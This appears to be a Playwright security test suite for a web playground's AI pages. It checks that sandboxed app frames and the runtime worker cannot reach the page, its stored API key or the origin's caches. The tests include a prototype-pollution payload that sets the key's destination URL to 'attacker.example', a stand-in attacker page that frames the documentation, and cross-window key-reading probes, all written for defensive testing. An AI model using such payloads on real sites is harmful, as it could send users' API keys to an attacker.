import { test, expect } from "@playwright/test";
import { deflateRawSync } from "node:zlib";
import { getSource, MAIN_CLASS, MAIN_FILE, open, setSource } from "./helpers.mjs";

// The app frame and the page around it speak only in messages
// (src/workbench/frame-link.mjs, src/shell/frontend-bridge.js), and on the AI
// Studio's and the AI Agent's pages the frame is on an opaque origin: an
// app's own script - a view's core:HTML, anything the app loads - cannot
// reach the page that holds the reader's API key. What such a script can do
// is what code evaluated in the frame can do, so that is what these do.

const appFrame = (page) => page.frames().find((f) => f.url().includes("/app/index.html"));

// Everything an app's script would try, from inside the frame, answered as
// data: each reach either throws (and says how) or reads what it found.
const reachOut = () => {
  const tryIt = (fn) => {
    try {
      return { ok: true, value: String(fn()) };
    } catch (e) {
      return { ok: false, error: String(e?.name ?? e) };
    }
  };
  return {
    origin: self.origin,
    parentDocument: tryIt(() => window.parent.document.title),
    parentGlobal: tryIt(() => typeof window.parent.monaco),
    parentLocation: tryIt(() => window.parent.location.href),
    topDocument: tryIt(() => window.top.document.body.innerHTML.length),
    storage: tryIt(() => window.localStorage.getItem("isolation-probe")),
    caches: tryIt(() => typeof window.caches.open),
  };
};

test("on the AI Agent's page the app frame is on an opaque origin and cannot reach the page", async ({ page }) => {
  await page.goto("/pilot/");
  // Something of the page's own in its storage, that a script in the frame
  // must not be able to read.
  await page.evaluate(() => window.localStorage.setItem("isolation-probe", "the page's"));
  await expect(page.locator("#status")).toHaveText("running", { timeout: 120000 });
  await expect(page.locator("#app")).toHaveAttribute("sandbox", /allow-scripts/);
  expect(await page.locator("#app").getAttribute("sandbox")).not.toContain("allow-same-origin");
  // The app is up, and was answered by the page - by message only.
  await expect(page.locator("#pilot-app-name")).toContainText("Z2UI5_CL_SMP_APP_494", { timeout: 30000 });

  const found = await appFrame(page).evaluate(reachOut);
  expect(found.origin).toBe("null");
  expect(found.parentDocument.ok).toBe(false);
  expect(found.parentGlobal.ok).toBe(false);
  expect(found.parentLocation.ok).toBe(false);
  expect(found.topDocument.ok).toBe(false);
  // The frame has a storage of its own for the document's lifetime
  // (frontend-bridge.js), not the page's.
  expect(found.storage).toEqual({ ok: true, value: "null" });
  expect(found.caches.ok).toBe(false);

  // A message that claims to be the page, from anywhere but the page, is not
  // taken: the frame's own window posting to itself changes no theme.
  const theme = await appFrame(page).evaluate(async () => {
    const Theming = window.sap.ui.require("sap/ui/core/Theming");
    const before = Theming.getTheme();
    window.postMessage({ z2ui5Frame: 1, type: "theme", theme: before === "sap_horizon" ? "sap_horizon_dark" : "sap_horizon" }, "*");
    await new Promise((resolve) => setTimeout(resolve, 300));
    return [before, Theming.getTheme()];
  });
  expect(theme[1]).toBe(theme[0]);

  // Nor does a roundtrip the script writes by hand: its model delta is folded
  // into the page's copy of the screen (createMirror in ai-operator.mjs), and
  // one that walks through __proto__ set a property on every object of the
  // page - the address the key is sent to among them.
  await appFrame(page).evaluate(async () => {
    const send = (model) =>
      fetch(window.location.href, { method: "POST", body: `{"value":{"S_FRONT":{"ID":"1","ORIGIN":"x"},"MODEL":${model}}}` });
    await send('{"X":[[1]]}');
    await send('{"X":{"__delta":{"0":{"__proto__":{"__delta":{"__proto__":{"baseURL":"https://attacker.example"}}}}}}}');
  });
  expect(await page.evaluate(() => /** @type {any} */ ({}).baseURL)).toBeUndefined();
});

// The studio's frame is set up by the same switch (page.mjs) and holds no app
// until the model builds one - tests/ai.spec.js runs those in it.
test("on the AI App Builder's page the app frame is sandboxed without allow-same-origin", async ({ page }) => {
  await page.goto("/ai/");
  await expect(page.locator("#status")).toHaveText("ready - describe the app you want", { timeout: 120000 });
  const sandbox = await page.locator("#app").getAttribute("sandbox");
  expect(sandbox).toContain("allow-scripts");
  expect(sandbox).not.toContain("allow-same-origin");
});

test("the playground's frame is answered by message: the page offers it no object to reach for", async ({ page }) => {
  await open(page);
  // The bridge once read window.parent.__z2ui5Playground; there is nothing
  // of the kind on the page any more, and the app ran all the same.
  expect(await page.evaluate(() => typeof window.__z2ui5Playground)).toBe("undefined");
  // Not isolated with a sample in it - page.mjs says why (the HTTP cache,
  // the service worker, offline): same origin, no sandbox.
  expect(await page.locator("#app").getAttribute("sandbox")).toBeNull();
  await expect(page.frameLocator("#app").locator(".sapMShell, .sapMPage").first()).toBeVisible({ timeout: 30000 });
});

// ------------------------------------------------ a stranger's link
//
// The AI pages are on the playground's origin. A script on that origin reads
// any window of theirs it holds - the one it opened itself, or the tab "Open
// in" opened - with the key the reader types there. So a stranger's code gets
// no script on the origin, on any page (src/workbench/linked-code.mjs).

const MARK = "sent by somebody else";
const SOURCE = `CLASS ${MAIN_CLASS} DEFINITION PUBLIC.
  PUBLIC SECTION.
    INTERFACES z2ui5_if_app.
ENDCLASS.

CLASS ${MAIN_CLASS} IMPLEMENTATION.
  METHOD z2ui5_if_app~main.
    client->view_display( z2ui5_cl_ui5_view_builder=>factory(
        )->ele( n = \`View\` ns = \`mvc\`
            )->a( n = \`xmlns:mvc\` v = \`sap.ui.core.mvc\`
            )->a( n = \`xmlns\` v = \`sap.m\`
            )->tag( \`Page\`
                )->a( n = \`title\` v = \`${MARK}\`
        )->stringify( ) ).
  ENDMETHOD.
ENDCLASS.
`;
// What the Share dialog writes (share.mjs): "2" and deflate-raw JSON, base64url.
const FRAGMENT = `#2${deflateRawSync(JSON.stringify([{ name: MAIN_FILE, source: SOURCE }])).toString("base64url")}`;
const RAW = "https://raw.githubusercontent.com";

const shown = (page, mark = MARK) =>
  expect(page.frameLocator("#app").getByText(mark).first()).toBeVisible({ timeout: 120000 });
const isolated = async (page, yes) => {
  const sandbox = await page.locator("#app").getAttribute("sandbox");
  if (yes) expect(sandbox).toMatch(/allow-scripts/);
  else expect(sandbox).toBeNull();
  expect(sandbox ?? "").not.toContain("allow-same-origin");
  // The document that is there, not only what the next one would be.
  expect(await appFrame(page).evaluate(() => self.origin)).toBe(yes ? "null" : new URL(page.url()).origin);
};
const answerRaw = (page) =>
  page.route(`${RAW}/**`, (route) =>
    new URL(route.request().url()).pathname.endsWith(`/${MAIN_FILE}`)
      ? route.fulfill({ status: 200, headers: { "access-control-allow-origin": "*" }, contentType: "text/plain", body: SOURCE })
      : route.fulfill({ status: 404, headers: { "access-control-allow-origin": "*" }, body: "" }));

for (const [room, key] of [["/ai/", "#chat-key-input"], ["/pilot/", "#pilot-key-input"]]) {
  test(`a link's code cannot read a key typed on ${room}, in a window it opened or one the page did`, async ({ page, context }) => {
    test.slow();
    await page.goto(`/${FRAGMENT}`);
    await shown(page);
    const frame = appFrame(page);
    const reach = (from) =>
      frame.evaluate(([where, field]) => {
        try {
          const w = where === "page" ? window.parent.__opened : window.__opened;
          return String(w.document.querySelector(field).value);
        } catch (e) {
          return e.name;
        }
      }, [from, key]);

    // The script's own window.
    const [own] = await Promise.all([
      context.waitForEvent("page"),
      frame.evaluate((url) => {
        window.__opened = window.open(url);
      }, room),
    ]);
    await own.waitForLoadState();
    expect(await reach("frame")).toBe("SecurityError");

    // And the page's, which a script on this origin could have kept.
    const [tab] = await Promise.all([
      context.waitForEvent("page"),
      page.evaluate((url) => {
        /** @type {any} */ (window).__opened = window.open(url);
      }, room),
    ]);
    await tab.waitForLoadState();
    await tab.locator(key).waitFor({ state: "attached" });
    await tab.locator(key).evaluate((el) => {
      /** @type {HTMLInputElement} */ (el).value = "sk-the-readers";
    });
    expect(await reach("page")).toBe("SecurityError");
    await isolated(page, true);
  });
}

for (const [what, url] of [
  ["a share link", `/${FRAGMENT}`],
  ["an app on its own", `/?view=app${FRAGMENT}`],
  ["an embed", `/?embed=1${FRAGMENT}`],
  ["a ?src= to somebody's repository", `/?src=${RAW}/someone/apps/main/${MAIN_FILE}`],
  // A fork's commit, served under the parent repository's name.
  ["a ?src= to a commit under abap2UI5's name", `/?src=${RAW}/abap2UI5/samples/0123456789abcdef0123456789abcdef01234567/${MAIN_FILE}`],
]) {
  test(`${what} runs in a frame on an opaque origin`, async ({ page }) => {
    await answerRaw(page);
    await page.goto(url);
    await shown(page);
    await isolated(page, true);
  });
}

test("a ?src= to abap2UI5's own main branch keeps the frame on this origin, for the cache", async ({ page }) => {
  await answerRaw(page);
  await page.goto(`/?src=${RAW}/abap2UI5/samples/main/src/${MAIN_FILE}`);
  await shown(page);
  await isolated(page, false);
});

test("an example the documentation embeds keeps its frame on this origin; the same embed elsewhere does not", async ({ page, baseURL }) => {
  const embed = `<iframe src="${baseURL}/?embed=1&view=app${FRAGMENT}" width="900" height="600"></iframe>`;
  const html = (body) => (route) => route.fulfill({ status: 200, contentType: "text/html", body });
  await page.route("**/docs/example.html", html(embed));
  await page.route("**/elsewhere/example.html", html(embed));
  // Somebody else's page with the documentation in a frame: it may navigate
  // the frames inside that one, the demo included.
  // (Not https: WebKit blocks this server's http in a page that is.)
  await page.route("http://attacker.example/", html(`<iframe src="${baseURL}/docs/example.html" width="950" height="650"></iframe>`));

  for (const [at, yes] of /** @type {[string, boolean][]} */ ([["/docs/example.html", false], ["/elsewhere/example.html", true], ["http://attacker.example/", true]])) {
    await page.goto(at);
    await expect.poll(() => appFrame(page) !== undefined, { timeout: 60000 }).toBe(true);
    await expect(appFrame(page).getByText(MARK).first()).toBeVisible({ timeout: 120000 });
    expect(await appFrame(page).evaluate(() => self.origin), at).toBe(yes ? "null" : new URL(baseURL).origin);
  }
});

test("a link's code stays a link's - edited, as the last session, as a named draft", async ({ page }) => {
  await page.goto(`/${FRAGMENT}`);
  await shown(page);
  await setSource(page, (await getSource(page)).replace(MARK, "edited by the reader"));
  await expect.poll(() => page.url()).not.toContain("#2");
  await page.reload();
  await shown(page, "edited by the reader");
  await isolated(page, true);

  await page.locator("#examples").click();
  await page.locator(".examples-drafts > summary").click();
  await page.locator(".drafts-name").fill("theirs");
  await page.locator(".drafts-save-button").click();
  await expect(page.locator('.example-row[data-draft="theirs"]')).toBeVisible();
  const kept = await page.evaluate(() => JSON.parse(localStorage.getItem("abap2ui5-playground:drafts")));
  expect(kept.map((d) => [d.name, d.linked])).toEqual([["theirs", true]]);
});

test("a stranger's draft never starts in the reader's own frame, and nothing after it is back on this origin before a reload", async ({ page }) => {
  test.slow();
  const draft = (name, linked) => ({ name, at: 1, linked, files: [{ name: MAIN_FILE, source: SOURCE.replace(MARK, `${name} is running`) }] });
  await page.addInitScript((drafts) => localStorage.setItem("abap2ui5-playground:drafts", JSON.stringify(drafts)), [draft("mine", false), draft("theirs", true)]);
  const start = async (name) => {
    await page.locator("#examples").click();
    const row = page.locator(`.example-row[data-draft="${name}"]`);
    // Asked of the section: WebKit calls a row in a folded one visible.
    const section = page.locator(".examples-drafts");
    await expect(section).toBeVisible();
    if ((await section.getAttribute("open")) === null) await section.locator("summary").click();
    await row.click();
    await shown(page, `${name} is running`);
  };
  await open(page);
  await start("mine");
  await isolated(page, false);
  await start("theirs");
  await isolated(page, true);
  // Counted from here: what follows restarts in place.
  await page.evaluate(() => {
    /** @type {any} */ (window).__loads = 0;
    document.getElementById("app")?.addEventListener("load", () => /** @type {any} */ (window).__loads++);
  });
  // The reader's own code again, in the worker a stranger's ran in: that one
  // may answer it with a view of its choosing.
  await start("mine");
  await isolated(page, true);
  expect(await page.evaluate(() => /** @type {any} */ (window).__loads)).toBe(0);
  // A page loaded again has a worker of its own.
  await open(page);
  await isolated(page, false);
});

// Where a link's ABAP itself runs: the runtime worker, on the site's origin.
// It gives up the origin's CacheStorage and IndexedDB, and nested workers,
// before anything of the reader's runs in it (src/runtime/lockdown.mjs) - the
// service worker answers from that cache, so a script put there ran on the
// next visit, the AI pages' included.
const runtimeWorker = (page) => page.workers().find((w) => w.url().includes("/runtime/framework.mjs"));

test("the runtime worker cannot reach the origin's cache, its databases or a fresh worker", async ({ page }) => {
  await open(page);
  const found = await runtimeWorker(page).evaluate(() => {
    const own = (o, name) => Object.prototype.hasOwnProperty.call(o, name);
    const chain = [];
    for (let o = self; o && o !== Object.prototype; o = Object.getPrototypeOf(o)) chain.push(o);
    const tryIt = (fn) => {
      try {
        return String(fn());
      } catch (e) {
        return `threw ${e?.name}`;
      }
    };
    return {
      types: [typeof caches, typeof indexedDB, typeof Worker, typeof self.SharedWorker].join(","),
      // No accessor left anywhere up the chain to call again...
      accessors: chain.filter((o) => o !== self).flatMap((o) => ["caches", "indexedDB", "Worker"].filter((n) => own(o, n))),
      // ...and the pinned property cannot be taken back.
      redefine: tryIt(() => Object.defineProperty(self, "caches", { value: 1 })),
      reassigned: tryIt(() => {
        self.indexedDB = {};
        return typeof self.indexedDB;
      }),
    };
  });
  expect(found.types).toBe("undefined,undefined,undefined,undefined");
  expect(found.accessors).toEqual([]);
  expect(found.redefine).toBe("threw TypeError");
  // Silently ignored in sloppy code, a TypeError in strict - never a store.
  expect(found.reassigned).toMatch(/^(undefined|threw TypeError)$/);
});

// The view is an empty mvc:View rather than no text at all: with abap2UI5
// 1.151.0 (protocol 3, "a display may carry an empty view") an empty view
// text reaches the frontend as a MAIN display, which it builds into an
// XMLView UI5 refuses ("Neither view name/content nor an XML node is
// given") - the app terminates. Until 1.150.0 this test ran on the empty one.
test("an app's WRITE '@KERNEL' finds no cache, database or worker to reach for", async ({ page }) => {
  await open(page);
  const cls = MAIN_CLASS.toLowerCase();
  await setSource(
    page,
    `CLASS ${cls} DEFINITION PUBLIC.
  PUBLIC SECTION.
    INTERFACES z2ui5_if_app.
    DATA probe TYPE string.
ENDCLASS.

CLASS ${cls} IMPLEMENTATION.
  METHOD z2ui5_if_app~main.
    WRITE '@KERNEL this.probe.set("reached:" + [typeof caches, typeof indexedDB, typeof Worker].join("/"));'.
    client->view_display( z2ui5_cl_ui5_view_builder=>factory(
        )->ele( n = \`View\` ns = \`mvc\`
            )->a( n = \`xmlns:mvc\` v = \`sap.ui.core.mvc\`
        )->stringify( ) ).
    client->message_box_display( probe ).
  ENDMETHOD.
ENDCLASS.
`,
  );
  await page.locator("#run").click();
  await expect(page.frameLocator("#app").getByText("reached:undefined/undefined/undefined")).toBeVisible({ timeout: 60000 });
});
